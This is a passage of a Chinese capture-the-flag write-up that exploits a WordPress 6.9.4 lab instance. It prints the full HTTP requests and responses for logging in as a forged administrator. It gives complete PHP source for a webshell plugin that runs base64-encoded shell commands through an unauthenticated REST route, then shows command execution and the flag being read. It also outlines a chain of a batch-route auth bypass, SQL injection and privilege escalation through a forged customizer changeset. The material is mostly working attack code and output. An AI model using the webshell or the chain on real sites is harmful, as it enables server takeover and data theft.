{"nav_menu_item[1800000043]":{"value":{"object_id":0,"object":"","menu_item_parent":0,"position":0,"type":"custom","title":"proof","url":"https://github.com/dinosn/wp2shell-lab","target":"","attr_title":"","description":"proof","classes":"","xfn":"","status":"publish","nav_menu_term_id":0,"_invalid":false},"type":"nav_menu_item","user_id":1}}
```

### 5-1 取 test cookie

```http
GET /wp-login.php HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Set-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

<!DOCTYPE html>
<html lang="zh-CN">
...
<input type="hidden" name="redirect_to" value="http://110.42.47.164:32018/wp-admin/" />
<input type="hidden" name="testcookie" value="1" />
```

### 5-2 用伪造的管理员登录

```http
POST /wp-login.php HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/x-www-form-urlencoded
Cookie: wordpress_test_cookie=WP%20Cookie%20check
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 141

log=w2s_a1b2c3d4e5f6&pwd=W2s%21Kq7nZ2pXvR4tLm9WbYc&wp-submit=Log+In&redirect_to=http%3A%2F%2F110.42.47.164%3A32018%2Fwp-admin%2F&testcookie=1
```

响应：

```http
HTTP/1.1 302 Found
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Set-Cookie: wordpress_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>; path=/wp-admin; HttpOnly
Set-Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>; path=/; HttpOnly
Location: http://110.42.47.164:32018/wp-admin/
Connection: close
Content-Type: text/html; charset=UTF-8
```

### 5-3 验证已登录（能在用户列表里看到自己）

```http
GET /wp-admin/users.php HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<tr id="user-1"><td class="username column-username has-row-actions">
  <strong><a href="user-edit.php?user_id=1">admin</a></strong><br />
  <div class="row-actions">... 管理员 ...</div>
</td></tr>
<tr id="user-<id>"><td class="username column-username has-row-actions">
  <strong><a href="user-edit.php?user_id=<id>">w2s_a1b2c3d4e5f6</a></strong><br />
</td></tr>
...
```

### 6-1 取插件上传 nonce

```http
GET /wp-admin/plugin-install.php?tab=upload HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<form method="post" enctype="multipart/form-data" class="wp-upload-form"
      action="http://110.42.47.164:32018/wp-admin/update.php?action=upload-plugin">
  <input type="hidden" id="_wpnonce" name="_wpnonce" value="<nonce>" />
  <input type="hidden" name="_wp_http_referer" value="/wp-admin/plugin-install.php?tab=upload" />
  <label class="screen-reader-text" for="pluginzip">...</label>
  <input type="file" name="pluginzip" id="pluginzip" />
  <input type="submit" name="install-plugin-submit" class="button" value="现在安装" />
</form>
```

### 6-2 上传 webshell 插件

`wp2shell-0f1e2d3c4b5a.zip` 内只有 `wp2shell-0f1e2d3c4b5a/wp2shell-0f1e2d3c4b5a.php`（898 字节，zip 共 646 字节）：

```php
<?php
/* Plugin Name: wp2shell-0f1e2d3c4b5a */
add_action('rest_api_init', function () {
    register_rest_route('wp2shell/v1', '/9a8b7c6d5e4f3a2b1c0d9e8f', array(
        'methods' => 'POST', 'permission_callback' => '__return_true',
        'callback' => function ($r) {
            if ($r->get_param('rm')) {
                require_once ABSPATH.'wp-admin/includes/plugin.php';
                deactivate_plugins(plugin_basename(__FILE__), true);
                @unlink(__FILE__);
                return new WP_REST_Response(array(
                    'marker' => '112233445566778899aabbcc', 'output' => 'WP2SHELL_REMOVED'));
            }
            ob_start(); passthru(base64_decode($r->get_param('c')).' 2>&1');
            $o = ob_get_clean();
            return new WP_REST_Response(array(
                'marker' => '112233445566778899aabbcc', 'output' => $o));
        },
    ));
});

```

multipart 报文（第二段是 zip 的原始字节，这里用 `<646 bytes of wp2shell-0f1e2d3c4b5a.zip>` 占位，其余逐字节照发）：

```http
POST /wp-admin/update.php?action=upload-plugin HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
Content-Type: multipart/form-data; boundary=----wp2shell5f3a9c1e7b2d4086
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Content-Length: 1062
Connection: close

------wp2shell5f3a9c1e7b2d4086
Content-Disposition: form-data; name="_wpnonce"

3f9c1d7e2a
------wp2shell5f3a9c1e7b2d4086
Content-Disposition: form-data; name="_wp_http_referer"

/wp-admin/plugin-install.php?tab=upload
------wp2shell5f3a9c1e7b2d4086
Content-Disposition: form-data; name="pluginzip"; filename="wp2shell-0f1e2d3c4b5a.zip"
Content-Type: application/zip

<646 bytes of wp2shell-0f1e2d3c4b5a.zip>
------wp2shell5f3a9c1e7b2d4086--
```

> `Content-Length: 1062` 是**含 646 字节 zip 原始数据**的真实长度；上面为了可读，把 zip 换成了占位符，所以正文看起来比 1062 短。实发时把占位符替换回 zip 字节，长度自然对上。

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<div class="updated"><p>插件安装成功。</p>
<p><a href="http://110.42.47.164:32018/wp-admin/plugins.php?action=activate&amp;plugin=wp2shell-0f1e2d3c4b5a%2Fwp2shell-0f1e2d3c4b5a.php&amp;_wpnonce=<nonce>" target="_parent">启用插件</a></p></div>
```

### 6-3 激活插件

```http
GET /wp-admin/plugins.php?action=activate&plugin=wp2shell-0f1e2d3c4b5a%2Fwp2shell-0f1e2d3c4b5a.php&_wpnonce=<nonce> HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 302 Found
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Location: http://110.42.47.164:32018/wp-admin/plugins.php?activate=true&plugin_status=all
Connection: close
Content-Type: text/html; charset=UTF-8
```

### 7-1 执行 `id`

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 13

{"c": "aWQ="}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc",
 "output":"uid=10001(wpuser) gid=10001(wpuser) groups=10001(wpuser)\n"}
```

### 7-2 列出根目录，发现 `/flag -> /tmp/flag`

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 57

{"c": "bHMgLWxhIC8gJiYgZWNobyAtLS0gJiYgbHMgLWxhIC90bXA="}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":
"total 64\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 .\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 ..\n
-rwxr-xr-x    1 root     root             0 Nov 19 04:26 .dockerenv\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 bin\n
drwxr-xr-x    5 root     root           340 Nov 19 04:26 dev\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 etc\n
lrwxrwxrwx    1 root     root            10 Nov 19 04:26 flag -> /tmp/flag\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 home\n
...\n
-rwxr-xr-x    1 root     root           672 Nov 19 04:26 start.sh\n
...\n
---\n
total 48\n
-rw-r--r--    1 root     root             0 Nov 19 04:26 .ctf-seeded\n
drwxr-xr-x    3 apache   apache        4096 Nov 19 04:26 apache\n
-r--------    1 wpuser   wpuser          39 Nov 19 04:26 flag\n
-rw-r--r--    1 root     root             2 Nov 19 04:26 httpd.pid\n
drwxr-xr-x    1 mysql    mysql         4096 Nov 19 04:26 mysql\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 run\n
drwxr-xr-x    1 apache   apache        4096 Nov 19 04:26 wp-content\n
-rw-r--r--    1 root     root            55 Nov 19 04:26 wp-load.php\n"}
```

### 7-3 读 flag（最终一击）

`c` = base64(`cat /flag`) = `Y2F0IC9mbGFn`。

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 21

{"c": "Y2F0IC9mbGFn"}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":"ISCTF{5e585de198f6ce4de76927c45df5056b}\n"}
```

### 7-4 读 /start.sh 还原部署逻辑

8 个 salt 都是启动时 `od -An -N32 -tx1 /dev/urandom` 现生成的 → 数据库里查不到、离线伪造登录 cookie 这条路是死的，只能真拿 RCE。

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 29

{"c": "Y2F0IC9zdGFydC5zaA=="}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":
"#!/bin/sh\n
echo $FLAG > /flag\n
export FLAG=flag{no_flag}\n
FLAG=flag{no_flag}\n
chown apache:apache /flag\n
chown -R apache:apache /var/www/localhost/htdocs\n
mariadb-install-db --user=mysql --group=mysql --datadir=/var/lib/mysql\n
mkdir /run/mysqld\n
chown mysql:mysql /run/mysqld\n
sed -i s/skip-networking//g /etc/my.cnf.d/mariadb-server.cnf\n
mariadbd-safe --nowatch\n
sleep 5\n
mariadb < /tmp/seed/db.sql\n
for key in AUTH_KEY SECURE_AUTH_KEY LOGGED_IN_KEY NONCE_KEY AUTH_SALT SECURE_AUTH_SALT LOGGED_IN_SALT NONCE_SALT; do\n
    salt=\"$(od -An -N32 -tx1 /dev/urandom | tr -d '[:space:]')\"\n
    export \"WP_${key}=${salt}\"\n
done\n
php83 /tmp/seed/seed-site.php\n
rm -rf /tmp/seed\n
httpd -D FOREGROUND\n"}
```

### 7-5 清理 webshell（自删）

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 11

{"rm": "1"}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":"WP2SHELL_REMOVED"}
```

---

## 0x09 复盘

**这道题真正的难点不在洞，在"排除"。**

版本是 6.9.4，落在一个 pre-auth 链的影响区间里。但因为题面写着"简单搭建"、主题叫 `Frontend Study Journal`、出题人还塞了一个 `frontend-study` 的"前端入门手记"博客进去，很容易被带偏去挖主题——尤其主题目录的 `.php` 全部返回 500（而不是 404），这个 500 看起来特别像"有东西"，实际上只是 Apache 直接执行了缺 WP 上下文的模板。

几个具体的红鲱鱼，值得记下来：

- **`wp-abilities/v1`**：WordPress 6.9 新引入的 Abilities API，`/abilities/<name>/run` 的 401/404 差异是个很漂亮的 oracle，我用它穷举了 100+ 个 ability 名。结果只有核心的 `core/get-site-info` 存在，且要登录。**这是个纯粹的时间陷阱。**
- **主题 `.php` 的 500**：看起来像"文件存在但有报错"，实际是模板被 Apache 直接执行、`get_header()` 之类 undefined。这个 500 是个可靠的存在性 oracle，但它只告诉你"这是标准主题的 5 个文件"。
- **`/wp-content/plugins/akismet/` 的 403**：PHP 全 403 但静态资源（`_inc/akismet.js`）200，看起来像"插件目录有特殊保护"，实际就是 Akismet 自带的 `.htaccess`。

**技术上真正值得记的两点：**

第一，**"只读注入"和"写库"之间不是靠 `INTO OUTFILE` 打通的，而是靠应用自身的写路径**。`UNION` 注入的伪行被当成 post 渲染、短代码触发 `wp_oembed_get()`、结果落到 `wp_posts`——这是一条完全走应用逻辑的写原语，不依赖数据库 FILE 权限。在没有 `INTO OUTFILE` 的 MySQL 上，这个思路是通用的。

第二，**"提权"不需要伪造 session，只需要伪造 changeset**。WordPress 的 Customizer 在 publish changeset 时会以 changeset 里记录的 `user_id` 身份应用变更，而这个 `user_id` 就写在 `post_content` 的 JSON 里。所以只要能写一行 `customize_changeset`，就能"以 admin 的身份做任何事"，完全绕开密码学。

**最后一句**：`/start.sh` 里 `echo $FLAG > /flag` 紧跟 `FLAG=flag{no_flag}` 这个细节很有意思——它说明出题人预料到有人会去打 `env`，所以特意把变量覆盖掉了。这种"知道你会怎么打，所以提前堵上"的小设计，比漏洞本身更能看出题人的水平。

---

## 附录 A：人工核对点

下面这些值是**实测产物**，不是推测：

| 项 | 实测值 |
|---|---|
| 目标版本 | WordPress 6.9.4 |
| 表前缀 | `wp_` |
| admin ID | `1` |
| 种下的 oEmbed cache ID | `9`, `10`, `11` |
| 时间盲注基线 | fast `0.299s` / slow `4.316s` |
| 路由混淆响应码 | `207 Multi-Status` |
| 创建的管理员 | `w2s_a1b2c3d4e5f6` |
| RCE 身份 | `uid=10001(wpuser) gid=10001(wpuser) groups=10001(wpuser)` |
| flag 位置 | `/flag` → `/tmp/flag`（39 字节，`-r-------- wpuser`） |
| **flag** | **`ISCTF{5e585de198f6ce4de76927c45df5056b}`** |

## 附录 B：一句话版本

```
POST /wp-json/batch/v1  (嵌套 batch 混淆，跳过鉴权)
  → 内层 GET /wp/v2/users?author_exclude=0) OR (...)-- -   (SQLi)
    → /wp/v2/widgets 透传 per_page=-1&orderby=none
      → UNION 注入伪 post + [embed] 短代码 → 真实写入 oembed_cache
        → 伪造 7 行伪 post（changeset 提权 + parse_request 重入）
          → 内层 POST /wp/v2/users 创造管理员
            → 登录 → 上传插件 → RCE → cat /flag
```
